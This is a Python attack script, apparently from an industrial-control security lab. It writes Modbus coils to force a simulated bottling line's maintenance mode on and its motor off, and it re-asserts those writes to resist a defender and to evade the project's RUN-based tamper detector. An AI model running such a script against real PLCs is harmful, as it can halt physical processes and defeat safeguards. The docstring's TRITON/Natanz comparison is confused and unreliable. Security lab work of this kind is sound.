#!/usr/bin/env python
"""New attack, no original counterpart — the third maintenance-mode
attack, along an availability axis rather than force_maintenance_overflow.py's
quantity or force_maintenance_underfill.py's quality. Those two leave the
line visibly running (CONTACT/LEVEL keep cycling, RUN stays 1) while
degrading what comes out of it. This one instead freezes the line's own
corrective behavior — but, same as the other two, without ever touching
RUN.

Real-world precedent: TRITON/TRISIS (2017, a Saudi petrochemical plant)
targeted the Safety Instrumented System itself — not a process actuator
directly, but the control system's own automatic corrective reaction to
its sensors (the trip that would otherwise shut the process down once a
monitored condition went unsafe). This attack reproduces that shape
structurally: MOTOR_MAINTENANCE (ARCHITECTURE.md §6.4) doesn't disable a
safety trip specifically, but it does disable the state machine's own
routine corrective action — moving a full bottle away from the station
once LEVEL trips (ARCHITECTURE.md §6, the IDLE transition) — the same
way TRITON aimed to disable Natanz's. Mai, grounding this one: asked
"what attacks are actually realistic in the field?" before picking this
direction, 2026-10-07.

Honesty check, same spirit as force_maintenance_underfill.py's own: this
is NOT invisible. A full bottle sitting motionless at the station is
plainly visible in the frontend's World View, unlike the underfill
attack's subtler symptom. What IS hidden is which register betrays it:
RUN keeps reading exactly as the operator left it (this script never
writes it, same as the other two maintenance-mode attacks), so
tampering never shows up as a RUN anomaly, and `tamperWarning`
(ARCHITECTURE.md §6.2) — the only defense this project has — watches
RUN write-rate alone. Nothing here is a RUN write at all, so this
attack is completely invisible to that defense, and no Stop/Start cycle
from the HMI can clear it either (MOTOR_MAINTENANCE means RUN has no
effect on MOTOR for as long as this runs, same finding as
force_maintenance_underfill.py) — only clearing the maintenance Coil
itself would.

Deliberately does NOT touch RUN or NOZZLE — start the line from the HMI
first, same as the other maintenance-mode attacks. If no bottle is at
the station yet when this engages, the belt simply never moves at all
and nothing ever reaches it; if one is already filling, the attack's
effect is invisible until it finishes (LEVEL trips) and the state
machine tries, and fails, to move it away.
"""

import argparse
import time

from common import (
    LEVEL,
    MOTOR,
    MOTOR_MAINTENANCE,
    UNIT_ID,
    connect,
    run_until_interrupted,
)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=502)
    parser.add_argument(
        "--verify",
        action="store_true",
        help="count CONTACT pulses (new bottles reaching the station) since the freeze engaged, reported once per second — should stay at 0",
    )
    args = parser.parse_args()

    client = connect(args.host, args.port)

    print(f"Engaging MOTOR_MAINTENANCE, then forcing MOTOR=0 on {args.host}:{args.port} (Ctrl+C to stop)...")
    print("Start the line from the HMI if it isn't already running — RUN is left untouched by this script.")

    contact_pulses = 0
    last_contact = False
    last_report = time.monotonic()

    def step():
        nonlocal contact_pulses, last_contact, last_report

        # Re-assert every iteration, same reasoning as the other
        # maintenance-mode attacks: a defender clearing MOTOR_MAINTENANCE
        # (or MOTOR itself) by hand should have to fight this loop rather
        # than have it silently end after one write pair.
        client.write_coil(MOTOR_MAINTENANCE, True, slave=UNIT_ID)
        client.write_coil(MOTOR, False, slave=UNIT_ID)

        if not args.verify:
            return

        rr = client.read_discrete_inputs(LEVEL, count=2, slave=UNIT_ID)
        if rr.isError():
            return
        level, contact = rr.bits[0], rr.bits[1]
        if contact and not last_contact:
            contact_pulses += 1
        last_contact = contact

        now = time.monotonic()
        if now - last_report >= 1.0:
            stuck = " — a full bottle is parked at the station, LEVEL stuck on" if level else ""
            print(f"  {contact_pulses} new bottle(s) have reached the station since the freeze engaged{stuck}")
            last_report = now

    run_until_interrupted(client, step)


if __name__ == "__main__":
    main()
